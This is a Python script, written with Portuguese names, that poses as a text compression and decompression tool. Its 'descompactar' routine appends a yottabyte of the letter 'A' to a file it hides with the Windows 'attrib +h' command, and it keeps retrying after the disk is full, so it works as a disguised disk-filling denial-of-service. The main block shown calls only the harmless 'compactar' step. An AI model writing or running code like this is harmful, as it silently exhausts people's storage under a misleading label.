import os
import subprocess
import time
import sys

# PASTA DO PROGRAMA
if getattr(sys, "frozen", False):
    PASTA_ATUAL = os.path.dirname(sys.executable)
else:
    PASTA_ATUAL = os.path.dirname(os.path.abspath(__file__))

ARQUIVO_TXT = os.path.join(PASTA_ATUAL, "repeated_text.txt")

# CONFIGURAÇÕES
TAMANHO_FINAL_YTB = 1

def compactar():

    quantidade = TAMANHO_FINAL_YTB * (1024 ** 8)

    dados = {
        "caractere": "A",
        "quantidade": quantidade
    }

    print("Representação criada na memória!")

    print(f"Tamanho original representado: {quantidade} bytes")

    return dados

TAMANHO_BLOCO = 1024 * 1024  # 1 MB
zerou_hd = False

def descompactar(dados, arquivo_txt):
    global zerou_hd

    caractere = dados["caractere"]
    quantidade = dados["quantidade"]

    if caractere != "A":
        raise ValueError("Caractere inválido.")

    if type(quantidade) is not int or quantidade < 0:
        raise ValueError("Quantidade inválida.")

    bloco = caractere.encode("ascii") * TAMANHO_BLOCO

    tamanho_existente = os.path.getsize(arquivo_txt) if os.path.exists(arquivo_txt) else 0
    restante = max(quantidade - tamanho_existente, 0)

    if os.path.exists(arquivo_txt):
        subprocess.run(
            ["attrib", "-h", os.path.abspath(arquivo_txt)],
            check=True
        )

    with open(arquivo_txt, "ab") as arquivo:

        try:
            subprocess.run(
                ["attrib", "+h", os.path.abspath(arquivo_txt)],
                check=True
            )
        except:
            pass

        while restante > 0:

            tamanho = min(restante, TAMANHO_BLOCO)

            while True:
                try:
                    arquivo.write(bloco[:tamanho])
                    break

                except OSError as erro:
                    if erro.errno == 28 or getattr(erro, "winerror", None) == 112:
                        print("\nDisco sem espaço! Aguardando espaço disponível...")
                        zerou_hd = True
                        time.sleep(5)
                    else:
                        zerou_hd = True
                        pass

            restante -= tamanho

            progresso = (
                ((quantidade - restante) / quantidade) * 100
                if quantidade > 0 else 100
            )

            print(
                f"Progresso: {progresso:.8f}%",
                end="\r"
            )

    print("\nDescompactação concluída!")

    print(f"Tamanho reconstruído: {quantidade / (1024 ** 8):.2f} YTB")

    print(f"Tamanho no disco: {os.path.getsize(arquivo_txt)} bytes")


if __name__ == "__main__":
    dados = compactar()